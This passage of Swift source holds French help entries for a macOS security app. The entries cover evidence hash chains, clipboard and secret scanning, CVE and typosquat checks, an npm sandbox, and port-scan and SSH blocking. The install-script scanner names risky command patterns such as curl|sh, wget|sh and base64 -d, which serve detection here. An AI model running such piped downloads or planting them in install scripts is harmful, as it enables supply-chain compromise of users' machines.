                • Vérification : l'outil MCP en lecture seule `get_forensic_evidence_bundles` renvoie une valeur `integrity` pour chaque lot : `verified`, `manifest_altered`, `artifact_altered:<nom>`, `artifact_missing:<nom>`, `not_anchored` (un lot créé avant la chaîne, ou dont la ligne a été supprimée) ou `chain_broken` (la chaîne est rompue et sa partie lisible ne contient aucune ligne pour ce lot, qui ne peut donc pas être vérifié). Il renvoie aussi `chainOk` et `chainBrokenAt` pour toute la chaîne, et `missingBundles` pour les lots que la chaîne cite et qui ont disparu.
                • Marque de départ et tête de la chaîne : un nouveau journal commence par une marque de départ (une ligne pour le lot `@genesis`). Dans un journal qui en a une, un lot capturé après la marque mais sans ligne est `anchor_removed` (sa ligne a été coupée à la fin) ; un lot antérieur à la marque reste `not_anchored`. `get_forensic_evidence_bundles` et `get_incident_timeline` renvoient aussi `chainHead` (`seq` est le nombre de lignes, `chain` le hachage de la dernière). Conservez-le en dehors de ce Mac et redonnez-le plus tard comme `witness` (`SEQ:HASH`) : `chainWitness` vaut alors `consistent`, `truncated` (moins de lignes qu'avant), `diverged` (le hachage de cette ligne diffère), `invalid` ou `chain_broken`. La tête de chaque nouvelle ligne est aussi écrite dans le journal système (étiquette `roamswitch-evidence`). Chaque manifeste note la durée de la capture (`durationMs`) et le moment où chaque artefact a été terminé (`elapsedMs`).
                • Quand la chaîne n'est plus continue : aucune ligne n'est ajoutée à ce journal, pour ne pas masquer l'endroit où elle s'est rompue. Il est conservé sous un nom qui commence par `chain-broken-`, un nouveau journal est commencé et vous êtes averti une fois. Le nouveau journal commence par le nom et le SHA-256 du journal conservé. Les journaux conservés ne sont jamais supprimés. La cause est soit une modification du journal, soit un défaut des versions précédentes, qui pouvaient enregistrer deux lots en même temps. `get_forensic_evidence_bundles` et `get_incident_timeline` énumèrent les journaux conservés dans `earlierBrokenLogs` (`chainOk` ne concerne que le journal utilisé actuellement). Un lot enregistré après l'endroit où un journal conservé s'est rompu apparaît comme `chain_broken`. Si trop de journaux ont été conservés, aucun nouveau journal n'est commencé : déplacez-les dans un autre dossier comme l'indique la notification.
                • Limite : c'est de la détection d'altération, pas de la prévention. Une personne qui peut réécrire à la fois le dossier et le journal peut fabriquer un historique cohérent.
                """,
                recommendation: "Avant de vous appuyer sur un lot dont `integrity` n'est pas `verified`, vérifiez si le dossier a été modifié. `not_anchored` apparaît aussi pour les lots créés avant la chaîne."
            ),
            LocalizedEntry(
                id: "feat_security_activity_log",
                title: "Journal d'activité de sécurité (recherche, filtres et graphique temporel sur tous les incidents)",
                summary: "Unifie la chronologie des incidents de confinement et les détections confirmées de logiciels malveillants dans les pièces jointes des e-mails en un seul écran, consultable par mot-clé, filtrable par catégorie/gravité, et explorable via un graphique temporel.",
                details: """
                • Pour l'ouvrir : menu « Audit de sécurité Mac » → « 📈 Journal d'activité de sécurité… ».
                • Sources de données : la chronologie des incidents de confinement (feat_containment_incident_timeline, les 200 plus récents) combinée aux détections de logiciels malveillants confirmées par la protection des téléchargements webmail (feat_webmail_download_guard).
                • Filtres : catégorie (usurpation ARP, fichier leurre de rançongiciel, Air-Gap lié à XProtect, anomalie de port, ClickFix, enregistrement d'exécution, détection d'entropie de rançongiciel, honeytoken, surveillance des identifiants du navigateur, détection de reverse shell, surveillance des paramètres réseau, téléchargement dangereux), gravité (toutes/info/warning/critical), période (dernières 24 heures / 3 derniers jours / 7 derniers jours / toute la période), et recherche en texte libre (correspondance de sous-chaîne insensible à la casse sur le résumé, le détail et le nom de catégorie).
                • Graphique temporel : histogramme du nombre de détections sur la période choisie — barres horaires pour une fenêtre de 72 heures ou moins, journalières au-delà, la bascule étant automatique. Cliquez sur une barre pour limiter la liste à cette tranche horaire ; cliquez à nouveau pour annuler.
                • Limite d'affichage : affiche jusqu'aux 500 entrées les plus récentes (un message vous prévient s'il y en a davantage et suggère d'affiner les filtres).
                • Export : export CSV (Pro). Dans les exports CSV (historique des notifications, audit des journaux, journal d'activité, analyses CVE et similaires), une cellule qui commence par =, +, -, @, une tabulation ou un retour chariot reçoit un ' devant, pour qu'un tableur ne l'exécute pas comme une formule (un paquet npm @scope/pkg reçoit aussi le ').
                • Différence avec les écrans voisins : « Audit des journaux de sécurité Mac » porte sur une autre source, le journal unifié de macOS lui-même (sudo, SSH, Gatekeeper, XProtect). « Historique des notifications » est le registre de 7 jours de chaque bannière envoyée par RoamSwitch. Cet écran est le seul endroit pour rechercher dans les décisions de confinement propres à RoamSwitch.
                """,
                recommendation: "Utilisez-le pour revoir ce qui s'est passé après une coupure automatique, ou pour comparer les tendances de détection par catégorie et par période."
            ),
            LocalizedEntry(
                id: "feat_notification_history",
                title: "Historique des notifications (semaine écoulée)",
                summary: "Conserve chaque notification envoyée par RoamSwitch pendant 7 jours afin que vous puissiez revoir les alertes manquées. Les événements enregistrés dans l'historique sans bannière, comme une détection de signature de test EICAR, apparaissent aussi ici. Disponible dans l'édition gratuite.",
                details: """
                • Ouvrir : Audit de sécurité Mac → « 🔔 Historique des notifications… ».
                • Conservation : 7 jours ; les entrées plus anciennes sont automatiquement supprimées à chaque nouvel enregistrement.
                • Contenu : heure, titre et corps, y compris les alertes de menace, les événements de connexion de la Protection des liens, les détections ClickFix et de clé secrète, et les coupures automatiques.
                • Signature de test EICAR : le fichier de test inoffensif standard de l'industrie n'est pas une vraie menace, donc il n'est ni mis en quarantaine ni bloqué et aucune bannière ne s'affiche ; il est seulement enregistré ici. Ceci vaut également pour la protection des téléchargements, les analyses rapides et les analyses planifiées.
                • Langue : titres et textes s'affichent dans la langue choisie maintenant dans l'app, et non dans celle en vigueur lors de l'enregistrement. Les changements de niveau de protection et les avis de redémarrage automatique du watchdog y figurent aussi. Les notifications enregistrées avant cette prise en charge restent dans leur langue d'origine.
                • Un assistant IA peut le lire via l'outil MCP `get_notification_history`.
                • Alertes du même type : les alertes du même type qui ne diffèrent que par leurs valeurs (un numéro de port, une adresse) n'affichent une bannière et un son qu'une fois toutes les 10 minutes. Celles retenues sont tout de même enregistrées ici à chaque fois. Les détections protégées (feat_automation_safety) et les avis d'état d'isolement ne sont jamais retenus par ce mécanisme.
                """,
                recommendation: "Si vous avez manqué une notification en déplacement ou occupé, vérifiez-la ici."
            ),
            LocalizedEntry(
                id: "feat_secret_leak_auditor",
                title: "Protection du presse-papiers (avertissement de collage de clé API & suppression des commandes ClickFix)",
                summary: "Surveille le presse-papiers uniquement sur l'appareil, avertit lorsqu'une clé API ou une clé privée a été copiée afin que vous ne la colliez pas par erreur, et vide automatiquement le presse-papiers lorsque vous copiez une commande malveillante qu'un site d'arnaque veut vous faire exécuter (ClickFix). Activé par défaut dans l'édition gratuite.",
                details: """
                • Surveillance : vérifie les changements du presse-papiers environ une fois par seconde. Le contenu n'est jamais envoyé ni stocké.
                • Clés détectées : clés API et jetons d'OpenAI, Anthropic, GitHub, AWS, Hugging Face, Google AI / Gemini, Slack et Stripe, ainsi que les clés privées RSA / SSH. Également les phrases de récupération de portefeuille crypto (BIP39) et les clés privées Bitcoin (WIF/BIP32), toutes deux vérifiées par somme de contrôle pour limiter les faux positifs.
                • Pour les clés secrètes : notification uniquement (« Clé confidentielle détectée dans le presse-papiers ») ; le presse-papiers n'est pas vidé, car une clé divulguée peut encore être révoquée et renouvelée ensuite.
                • Pour les commandes ClickFix : notification (« Commande suspecte détectée dans le presse-papiers ») et le presse-papiers est vidé immédiatement, empêchant le collage où qu'il soit destiné : Terminal, Éditeur de scripts, Spotlight ou ailleurs. Cela complète feat_clickfix_guard, qui surveille l'historique du shell.
                """,
                recommendation: "Après avoir copié une clé API, faites attention à l'endroit où vous la collez, surtout dans les chats IA et les formulaires Web. Si vous l'avez partagée par erreur, révoquez-la et réémettez-la immédiatement."
            ),
            LocalizedEntry(
                id: "feat_secret_leak_audit_tool",
                title: "Audit manuel des fuites de secrets / clés API (coller du texte ou analyser un dossier entier)",
                summary: "Un outil d'audit à la demande qui vérifie instantanément le texte collé ou analyse un dossier récursivement, affichant les numéros de ligne, les valeurs masquées et les étapes de révocation pour chaque type de clé. Disponible dans l'édition gratuite.",
                details: """
                • Ouvrir : Protection contre les malwares → « 🔑 Auditer manuellement les fuites de secrets/clés API… », ou l'outil MCP `audit_secrets` (avec `text` ou `path`).
                • Méthode : expressions régulières plus un score d'entropie de Shannon. Les valeurs détectées sont affichées masquées.
                • Analyse de dossier : `.git`, `node_modules`, `target`, `vendor`, `dist`, `build`, `__pycache__` et `venv` sont ignorés automatiquement, tout comme les fichiers de plus de 2 Mo et les binaires.
                • Avis de permission : choisir un dossier protégé comme Bureau ou Téléchargements affiche d'abord un avis unique expliquant pourquoi l'accès est nécessaire et que l'analyse est Zero Telemetry, avant la demande de macOS.
                • `audit_secrets` a, pour un chemin de répertoire, l'argument booléen facultatif `include_build_output`. L'analyse récursive du dossier ne lit pas dist ni build, afin de ne pas signaler deux fois le code généré ; les fichiers qu'un site web publie restaient donc non vérifiés. Avec `include_build_output` à true, elle lit aussi les dossiers dist, build, out, .next/static, .output/public, .svelte-kit/output, public et static du projet (ou le dossier lui-même si aucun n'existe) et cherche les clés API, clés privées et clés de crypto-actifs intégrées, les JWT et les source maps (fichiers .map) qui n'ont pas à se trouver en production, puis ajoute `buildOutput` au résultat. Une valeur trouvée n'est affichée que par ses 4 premiers caractères et sa longueur. Les limites sont 5 Mo par fichier, 200 Mo au total et 20 000 fichiers. Un lien symbolique n'est suivi que s'il reste dans le dossier.
                • S'exécute sur un fil d'arrière-plan sans geler l'interface. Rien n'est envoyé nulle part.
                """,
                recommendation: "Utilisez cet outil avant de publier un dépôt ou de coller du code dans un chat IA."
            ),
            LocalizedEntry(
                id: "feat_package_cve_scan",
                title: "Vérification CVE des paquets (Homebrew + 7 écosystèmes dont npm / PyPI / crates.io, Zero Telemetry)",
                summary: "Compare les paquets Homebrew installés et les fichiers de verrouillage de dépendances dans les dossiers de projet que vous choisissez à des cartes de CVE connues conservées sur l'appareil. L'analyse elle-même n'effectue aucune requête réseau. Disponible dans l'édition gratuite.",
                details: """
                • Ouvrir : Protection contre les malwares → « 📦 Vérification CVE des paquets (Homebrew)… ». Pour les dépendances, ajoutez des dossiers de projet dans l'onglet Dépendances.
                • Homebrew : `brew list --versions` est comparé à une table formule-vers-CPE générée à partir de vraies données NVD. Les résultats portent un niveau de confiance : confirmed (table vérifiée) ou gray (correspondance de mot-clé non vérifiée, pouvant être un faux positif).
                • Dépendances : analyse package-lock.json / requirements.txt / Pipfile.lock / poetry.lock / Cargo.lock / Gemfile.lock / composer.lock / go.sum / pom.xml et les compare aux cartes de CVE connues pour npm, PyPI, crates.io, RubyGems, Packagist, Go et Maven (issues d'OSV.dev, CVSS 7,0 ou plus).
                • Diffusion des données : les cartes de CVE sont récupérées environ une fois par semaine depuis un manifeste signé, en réception seule. Avant leur récupération, elles s'affichent comme non encore téléchargées et ne détectent rien.
                • Outils MCP : `run_package_cve_scan` (Homebrew) et `run_package_cve_scan_languages` (dépendances, argument `watchedFolders`).
                • Quand rien n’a été vérifié : sans Homebrew, avec un brew en échec ou sans paquet, la fenêtre affiche un « rien n’a été vérifié » gris au lieu du « rien trouvé » vert (homebrewInventory de `run_package_cve_scan` vaut brew_missing ou brew_failed). Quand la mise à jour des données CVE échoue, la fenêtre et le menu indiquent la dernière mise à jour réussie et la cause de l’échec, également dans feedUpdates de `get_guard_status`.
                • Quand les mises à jour s'arrêtent : si le programme de mise à jour n'a pas vérifié un jeu de données utilisé depuis une semaine (deux semaines pour les deux cartes CVE, récupérées une fois par semaine ; une vérification échouée compte comme une vérification), le menu affiche une ligne d'avertissement avec le nom du jeu de données et la date de la dernière vérification. Dans `get_guard_status`, la protection signedUpdates est à off avec la raison state_stale, et ce jeu de données a stale: true dans feedUpdates. Sont concernés la carte CVE des paquets et les règles web, la liste des liens tant que les mises à jour automatiques de la protection des liens sont activées (Pro), et la carte CVE du scan actif tant que le scan actif est activé. Redémarrer RoamSwitch lance une vérification immédiate. Un jeu de données jamais vérifié n'est pas compté comme arrêté ; les fenêtres affichent « Pas encore mis à jour ».
                • Vérification automatique (Pro, activée par défaut) : sans ouvrir la fenêtre ni utiliser MCP, quand l'écriture d'un lockfile d'un dossier de projet enregistré s'est calmée, juste après le démarrage et une fois par jour, elle vérifie si les dépendances contiennent une vulnérabilité dont la CISA a confirmé l'exploitation (KEV) ou dont l'EPSS est de 0,9 ou plus et qu'aucune acceptation en cours ne couvre, et vous prévient (les cartes CVE et la liste KEV changent chaque jour, un lockfile inchangé peut donc devenir concerné). Rien n'est envoyé. Une notification par vérification ; ce qui a été signalé n'est pas répété (c'est signalé de nouveau si c'est corrigé puis revient). Un écosystème sans carte CVE est considéré comme non vérifié et ne dit rien, et tant qu'aucun dossier n'est enregistré, elle ne fait rien (raison no_folders_registered). Désactivez-la avec « Vérifier automatiquement les vulnérabilités des dépendances (Pro) » dans le menu ; son état est dependencyWatch dans `get_guard_status`. L'édition Linux a la même fonction (le démon s'en charge, sans distinction Pro).
                • Node.js lui-même : un Node.js qui n’appartient ni à Homebrew ni à MacPorts (installateur officiel, nvm, fnm, Volta, asdf, mise ou n, tarball sous /opt, etc.) est aussi examiné. La version est lue sans exécuter le binaire, ajoutée à la liste Homebrew sous la forme `node <version>` et comparée aux lignes node de la même carte. Sur un Mac sans Homebrew, ce qui a été trouvé compte quand même comme examiné.
                • PHP lui-même : un PHP qui n’appartient ni à Homebrew ni à MacPorts (MAMP, XAMPP, tarball ou compilation depuis les sources sous /usr/local ou /opt, phpbrew, asdf, phpenv ou mise) est aussi examiné. La version est lue sans exécuter le binaire, ajoutée à la liste Homebrew sous la forme `php <version>` et comparée aux lignes php de la même carte.
                • Niveau : chaque constat du résultat MCP porte tier (kev = sur la liste KEV de la CISA, epss_high = EPSS de 0,9 ou plus, info = le reste). `format: "sarif"` renvoie du SARIF 2.1.0.
                """,
                recommendation: "Exécutez régulièrement l'analyse Homebrew, enregistrez les projets actifs dans l'onglet Dépendances, et mettez à jour rapidement les paquets présentant des CVE graves."
            ),
            LocalizedEntry(
                id: "feat_lockfile_tamper_guard",
                title: "Surveillance des altérations de fichiers de verrouillage de dépendances (Lockfile FIM, Pro)",
                summary: "Surveille en continu package-lock.json / yarn.lock / pnpm-lock.yaml / npm-shrinkwrap.json via une référence SHA-256, détectant les altérations externes via l'intégration continue ou la chaîne d'approvisionnement. Pro uniquement.",
                details: """
                • Comment ouvrir : activez/désactivez depuis l'élément de la barre de menus « 🔔/✅ Surveiller périodiquement l'altération des fichiers de verrouillage de dépendances (Pro) ».
                • Fichiers surveillés : les mêmes dossiers de projet enregistrés dans l'onglet « Dépendances » de « Vérification CVE des paquets » — pas de liste de dossiers distincte.
                • Détection : différence de référence SHA-256 via CryptoKit, avec détection quasi temps réel par FSEvents et une analyse de secours horaire.
                • Urgence de la notification : si npm/yarn/pnpm est en cours d'exécution au moment de la détection, cela est consigné dans l'historique des notifications avec une alerte discrète ; sinon, il s'agit d'une alerte critique standard. La détection elle-même n'est jamais ignorée dans les deux cas.
                • Désactivé automatiquement en cas de perte de la licence Pro.
                • Accepter les modifications : la référence n'avance jamais d'elle-même. Pour une modification faite par vous (p. ex. npm install), choisissez « Mettre à jour la référence des fichiers de verrouillage à l'état actuel… » dans la barre des menus pour que l'état actuel devienne la référence. Les modifications déjà signalées sont enregistrées, la même notification n'est donc pas répétée après un redémarrage de l'app.
                • Sans dossier à surveiller enregistré, rien n’est surveillé. L’élément de menu affiche « Aucun dossier à surveiller » et la protection est off dans `get_guard_status` (raison no_folders_registered). Enregistrez vos dossiers de projet dans « Vérification CVE des paquets ».
                """,
                recommendation: "Enregistrez les projets importants dans l'onglet « Dépendances » de « Vérification CVE des paquets » et laissez cette fonction activée (par défaut une fois Pro actif)."
            ),
            LocalizedEntry(
                id: "feat_package_lifecycle_script_scan",
                title: "Inventaire des scripts d'installation (scripts de cycle de vie package.json npm, Pro)",
                summary: "Répertorie les scripts preinstall/install/postinstall/prepare déclarés par les fichiers package.json sous node_modules. Vise à révéler le code exécuté sans condition lors de npm install — pas un verdict de menace. Pro uniquement.",
                details: """
                • Comment ouvrir : menu « Protection contre les malwares » → « 📦 Vérification CVE des paquets (Homebrew)… » → onglet « Scripts d'installation (npm) (Pro) ». Analyse les mêmes dossiers de projet que l'onglet « Dépendances ».
                • Portée : un niveau sous node_modules (plus un niveau supplémentaire pour les paquets @scope/). Ne descend jamais dans le node_modules propre d'un paquet.
                • Marquage à titre indicatif uniquement : les commandes correspondant à curl|sh, wget|sh, eval(, base64 -d ou node -e reçoivent un badge ⚠️ — une heuristique légère, pas un verdict ; de nombreux scripts légitimes (compilations de modules natifs, etc.) correspondent aussi.
                • Aucune connexion réseau, et rien n'est jamais exécuté — un inventaire purement statique.
                • Écart avec l'état vérifié : « Marquer l'état actuel comme vérifié » enregistre l'état actuel des paquets (commandes des scripts sous forme de hachages seulement, et présence ou non de code compilé). À partir de la liste suivante, les paquets qui ont gagné du code exécuté à l'installation depuis sont signalés : un script ajouté, un script dont la commande a changé, du code compilé ajouté (`binding.gyp`, `.node`, `.so`, `.dylib`, `.dll` ou un exécutable) et un nouveau paquet qui apporte l'un de ces éléments. Les scripts et paquets disparus ne sont pas signalés. Seule une personne peut marquer l'état comme vérifié ; ni la liste ni l'outil MCP ne le font (le résultat MCP contient `drift` et `baselineAcceptedAt`). L'enregistrement se trouve dans `~/Library/Application Support/RoamSwitch/package_install_baseline.json` (mode 0600).
                • Outil MCP : `run_package_lifecycle_script_scan` (argument `watchedFolders`, Pro uniquement).
                • Vérification automatique (Pro, activée par défaut) : sans utiliser la fenêtre ni MCP, l'app vérifie d'elle-même les dossiers de projet enregistrés lorsque package.json, un fichier de verrouillage ou node_modules/.package-lock.json change puis redevient calme, peu après le démarrage et une fois par jour. Elle cherche une augmentation du code exécuté à l'installation et des noms de dépendances proches de paquets connus, puis vous notifie (aucun réseau, rien n'est exécuté). Un dossier sans état confirmé n'est pas comparé ; on vous demande une seule fois de le vérifier et de l'enregistrer. Seule une personne peut marquer un état comme confirmé ; la vérification automatique ne modifie jamais cet enregistrement. Un élément du menu la désactive.
                """,
                recommendation: "Pour tout script marqué ⚠️, vérifiez si le paquet en a réellement besoin — soyez particulièrement attentif aux scripts postinstall de paquets peu familiers."
            ),
            LocalizedEntry(
                id: "feat_npm_audit_signatures",
                title: "Vérification des signatures / de la provenance npm (npm audit signatures, facultatif, Pro)",
                summary: "Contacte le registre npm pour vérifier les signatures/la provenance des paquets installés. La seule fonction de RoamSwitch qui communique avec npmjs.com — désactivée par défaut, nécessite une activation explicite et une confirmation à chaque exécution. Pro uniquement.",
                details: """
                • Activation : le commutateur « Activer la vérification des signatures npm » dans l'onglet « 📦 Vérification CVE des paquets » → « Vérification des signatures npm (facultatif) (Pro) ». Cela ne fait que débloquer le bouton « Exécuter l'audit » pour chaque dossier de projet — rien n'est envoyé de son propre chef. Chaque exécution est confirmée par « Contacter le registre npm ? ».
                • Fonctionnement : exécute `npm audit signatures` avec le dossier cible comme répertoire de travail, en contactant le registre npm (registry.npmjs.org). C'est la seule fonction de RoamSwitch qui communique avec npmjs.com.
                • Sortie : la sortie brute de la commande npm est affichée telle quelle (jamais interprétée). Un code de sortie non nul, ou des termes comme « invalid »/« missing registry signature » dans la sortie, reçoivent un léger marqueur d'attention.
                • Si la commande npm est introuvable, un message invite à installer Node.js/npm.
                • Outil MCP : `run_npm_audit_signatures` (argument `directory`, double verrouillage Pro + commutateur d'activation). `directory` n'est accepté qu'à l'intérieur d'un dossier de projet enregistré dans RoamSwitch. npm s'exécute avec le registre figé sur registry.npmjs.org, sans tenir compte de la configuration npm de l'utilisateur ou du projet, avec un délai de 90 secondes.
                """,
                recommendation: "N'activez cette fonction que pour un audit des dépendances avant déploiement ou lors de l'investigation d'une éventuelle compromission de la chaîne d'approvisionnement — elle n'a pas besoin de rester activée en permanence."
            ),
            LocalizedEntry(
                id: "feat_npm_sandboxed_install",
                title: "Installation npm/pnpm en bac à sable (roamswitch-npm, Pro)",
                summary: "Un véritable wrapper d'intervention — pas une simple détection — qui confine uniquement l'exécution des scripts preinstall/install/postinstall/prepare dans un bac à sable sans accès réseau (sandbox-exec), exécutant réellement l'installation à votre place. Pro uniquement.",
                details: """
                • Activation : le bouton « Installer » dans « 📦 Vérification CVE des paquets » → « Installation en bac à sable (npm/pnpm) (Pro) » place le wrapper en ligne de commande `roamswitch-npm` dans ~/Library/Application Support/RoamSwitch/bin/.
                • Flux en deux phases : ① La phase de téléchargement exécute `npm install --ignore-scripts` / `pnpm install --ignore-scripts` normalement, avec accès réseau. ② La phase des scripts exécute `npm rebuild` / `pnpm rebuild` (ainsi que `run prepare` si la racine en déclare un) sous un profil sandbox-exec avec `(deny network-outbound)`.
                • Mécanisme du bac à sable : la version Linux utilise bwrap pour restreindre le système de fichiers ; comme macOS ne dispose pas d'une technologie équivalente, un blocage réseau est utilisé à la place, vérifié sur du matériel réel (`(allow default)` + `(deny network-outbound)`). Les lectures/écritures de fichiers et le lancement de processus enfants ne sont pas restreints.
                • Alias shell : deux lignes d'alias faisant passer `npm`/`pnpm` par le wrapper peuvent être ajoutées au fichier de configuration de votre shell (facultatif, ajout uniquement — le contenu existant reste inchangé).
                • Aperçu : avant l'exécution, vous pouvez lister les scripts de cycle de vie du dossier du projet (le même analyseur que « Inventaire des scripts d'installation »).
                • Si sandbox-exec est indisponible ou échoue, il n'y a jamais de repli silencieux vers une exécution sans bac à sable. yarn n'est pas pris en charge. Il n'y a pas d'outil GTK/MCP — c'est un outil en ligne de commande utilisé depuis un terminal.
                """,
                recommendation: "Pour les projets contenant des paquets inconnus, ou les projets récupérés depuis des sources externes, utilisez `roamswitch-npm install` à la place d'un npm/pnpm install habituel."
            ),
            LocalizedEntry(
                id: "feat_typosquat_guard",
                title: "Détection de typosquatting (npm/pnpm package.json, Pro)",
                summary: "Compare les noms de dépendances de package.json à une liste de paquets npm populaires par distance d'édition (Levenshtein 1-2), signalant un éventuel typosquatting tel que expres→express ou loadash→lodash. L'application elle-même n'établit aucune connexion réseau pour cela. Pro uniquement.",
                details: """
                • Portée : uniquement les dependencies/devDependencies/optionalDependencies propres au projet dans package.json (peerDependencies est hors périmètre). node_modules (dépendances transitives déjà installées) est également délibérément hors périmètre — une faute de frappe est introduite au moment où une personne ajoute une dépendance à package.json.
                • Logique de comparaison : une implémentation DP standard de la distance de Levenshtein compare chaque nom de dépendance à une liste de paquets npm populaires. Les paquets avec portée (`@scope/pkg`) sont comparés par leur nom de base (`pkg`). Les candidats dont la longueur diffère de plus de 2 sont écartés par un préfiltre peu coûteux. Le seuil est une distance d'édition allant jusqu'à 2 pour les noms populaires de 8 caractères ou plus, distance 1 uniquement pour les noms plus courts.
                • Comparaison sans la terminaison js : un nom de dépendance qui se termine par `js` ou `.js` (nodemonjs, zustand.js) est aussi comparé, sans cette terminaison, à chaque nom populaire privé de la sienne (la terminaison fait dépasser le seuil à la distance simple). Seul le nom vérifié doit porter la terminaison : un vrai `chart` ou `core` n'est pas considéré comme une imitation de `chart.js` ou `core-js`. Les noms se terminant par `-js` ou `_js` (postcss-js) sont exclus de cette seconde comparaison.
                • Comment la liste reste à jour : la liste des noms de paquets populaires utilisée est distribuée par `PackageCveMapUpdater` via le même manifeste (récupéré environ une fois par semaine), réception uniquement et signé Ed25519 que les cartes CVE (une graine intégrée à la compilation plus une substitution à deux niveaux, en privilégiant celle dont le `mapVersion` est le plus récent). La liste peut être actualisée sans attendre une nouvelle version de l'application.
                • Information de référence, pas un verdict — une liste blanche connue supprime certains paquets légitimes ressemblants (par ex. preact), mais elle n'est pas exhaustive.
                • Pour l'ouvrir : onglet « 📦 Vérification CVE des paquets » → « Détection de typosquatting (Pro) », ciblant les mêmes dossiers de projet que l'onglet « Dépendances ». MCP : `run_typosquat_scan` (argument `watchedFolders`, Pro uniquement).
                • Vérification automatique (Pro, activée par défaut) : sans utiliser la fenêtre ni MCP, l'app vérifie d'elle-même les dossiers de projet enregistrés lorsque package.json, un fichier de verrouillage ou node_modules/.package-lock.json change puis redevient calme, peu après le démarrage et une fois par jour. Elle cherche une augmentation du code exécuté à l'installation et des noms de dépendances proches de paquets connus, puis vous notifie (aucun réseau, rien n'est exécuté). Un dossier sans état confirmé n'est pas comparé ; on vous demande une seule fois de le vérifier et de l'enregistrer. Seule une personne peut marquer un état comme confirmé ; la vérification automatique ne modifie jamais cet enregistrement. Un élément du menu la désactive.
                """,
                recommendation: "Vérifiez à nouveau chaque dépendance marquée ⚠️ pour une véritable faute de frappe — soyez particulièrement attentif aux noms de paquets inconnus."
            ),
            LocalizedEntry(
                id: "feat_dependency_source_scan",
                title: "Contrôle des sources de dépendances (pip / npm, Pro)",
                summary: "Lit les fichiers du projet et cherche les réglages qui permettent la confusion de dépendances (un paquet public prend la place d'un paquet privé du même nom) : extra-index-url de pip et portées npm venant d'un registre privé qu'aucun .npmrc ne fixe.",
                details: """
                • Ce qui est signalé : ① `pip_extra_index_url` – une ligne `--extra-index-url` / `extra-index-url` dans requirements*.txt, pip.conf, pyproject.toml ou uv.toml. pip interroge cette source et PyPI et prend la version la plus élevée ; un paquet public du même nom avec une version plus élevée l'emporte. ② `npm_scope_not_pinned` – un fichier de verrouillage npm (package-lock.json, npm-shrinkwrap.json, yarn.lock v1, pnpm-lock.yaml) résout des paquets d'une @portée depuis un registre autre que npmjs.org, et aucun .npmrc du projet, des dossiers au-dessus jusqu'au dossier enregistré, ou du dossier personnel n'associe cette portée avec `@portée:registry=`.
                • Ce qui n'est pas fait : aucun registre n'est interrogé pour savoir si un nom est libre, aucune requête réseau n'est envoyée et rien n'est exécuté. Un résultat est un avertissement sur un réglage, pas la preuve d'une attaque ; une source privée qui est le seul endroit où ces noms existent est quand même listée. Les identifiants contenus dans une URL sont supprimés, seul l'hôte est affiché.
                • Non couvert : les paquets npm sans portée issus d'un registre privé (aucune clé .npmrc ne peut les fixer), les fichiers yarn Berry (ils n'enregistrent pas la source), les sources Poetry, uv `[[tool.uv.index]]` et les URL d'index qui ne sont pas http(s).
                • Pour l'ouvrir : onglet « 📦 Vérification CVE des paquets » → « Sources des dépendances (Pro) », ciblant les mêmes dossiers de projet que l'onglet « Dépendances ». MCP : `run_dependency_source_scan` (argument `watchedFolders`, Pro uniquement).
                """,
                recommendation: "Pour pip, préférez un seul `--index-url` pointant vers un index privé qui reflète PyPI plutôt que `--extra-index-url`. Pour npm, ajoutez `@portée:registry=<votre registre>` au .npmrc du projet pour chaque portée privée."
            ),
            LocalizedEntry(
                id: "feat_port_scan_guard",
                title: "Détection des scans de ports entrants (blocage automatique, Pro)",
                summary: "Détecte une adresse IP source ayant contacté de nombreux ports différents (15 ou plus) en peu de temps (5 minutes) — la signature classique des outils de reconnaissance comme nmap/masscan — et vous en avertit. Une source de scan détectée est automatiquement bloquée pendant 10 minutes par défaut. Pro uniquement.",
                details: """
                • Fonctionnement : le helper privilégié surveille les journaux pf (filtre de paquets) via `tcpdump -i pflog0` et signale une adresse IP source qui atteint suffisamment de ports de destination distincts dans une courte fenêtre. La détection repose uniquement sur les journaux ; elle ne modifie ni n'inspecte jamais le contenu du trafic lui-même. Correspond à `port_scan_detect.rs` de l'édition Linux (nftables `log` + `journalctl`).
                • Blocage automatique : une source de scan détectée est ajoutée à une règle pf et bloquée pendant 10 minutes par défaut via `PFRulesetCoordinator`. Le blocage automatique peut être activé/désactivé indépendamment de la fonction de détection elle-même.
                • Notifications : une notification macOS est déclenchée à chaque détection (et blocage), également enregistrée dans la chronologie d'incidents unifiée.
                • Pour l'ouvrir : barre de menus → « Surveillance des ports et appareils » → « 🔍 Détection des scans de ports entrants (Pro) ». L'activation comme la désactivation passent par une boîte de dialogue de confirmation. Elle s'active automatiquement à l'activation de Pro (un choix de la désactiver est conservé). Tant que l'assistant privilégié n'est pas approuvé, rien ne se passe ; elle démarre d'elle-même une fois l'assistant approuvé. Seul le blocage automatique peut être désactivé séparément, avec « Bloquer automatiquement les sources de scans de ports entrants (10 min) » dans le même menu.
                """,
                recommendation: "Il n'existe pas de liste blanche par IP, et un blocage se lève automatiquement au bout de 10 minutes. Si vous exécutez régulièrement un outil de scan légitime chez vous ou au travail (inventaire d'actifs, scan de vulnérabilités, etc.), envisagez de désactiver le blocage automatique (en conservant uniquement la détection/notification) pendant son exécution, afin d'éviter des blocages répétés dûs à de faux positifs."
            ),
            LocalizedEntry(
                id: "feat_ssh_guard",
                title: "Détection et blocage de la force brute SSH (Pro)",
                summary: "Ne lit le journal de sshd que tant que la connexion à distance (SSH) est activée, détecte les sources qui échouent de nombreuses fois à se connecter en peu de temps et vous prévient. Par défaut, les nouvelles connexions SSH de cette source sont bloquées pendant une heure (4 fois plus longtemps à chaque récidive, jusqu'à 7 jours). Réservé à Pro.",
                details: """
                • Fonctionnement : l'assistant privilégié lit les lignes de sshd via `log stream` (le journal unifié). Rien n'est lu sur un Mac dont la connexion à distance est désactivée (une fois par minute, il vérifie seulement si le service est chargé). Comme le nom d'utilisateur d'une ligne est choisi par l'attaquant, l'assistant n'interprète pas les lignes lui-même : un processus distinct, aux privilèges abaissés, s'en charge. L'adresse source est lue à la fin de la ligne (la partie écrite par sshd lui-même) ; une fausse adresse glissée dans un nom d'utilisateur ne peut donc pas faire bloquer un tiers. Les lignes écrites par autre chose que sshd (par exemple `logger -t sshd`) sont ignorées.
                • Échecs comptés : `Failed password`, `Invalid user`, déconnexion avant authentification et `maximum authentication attempts exceeded`. Une même tentative apparaît sur plusieurs lignes et n'est pas comptée deux fois ; `Failed publickey` n'est pas compté. Par défaut : 6 en 10 minutes. L'IPv6 est compté par /64.
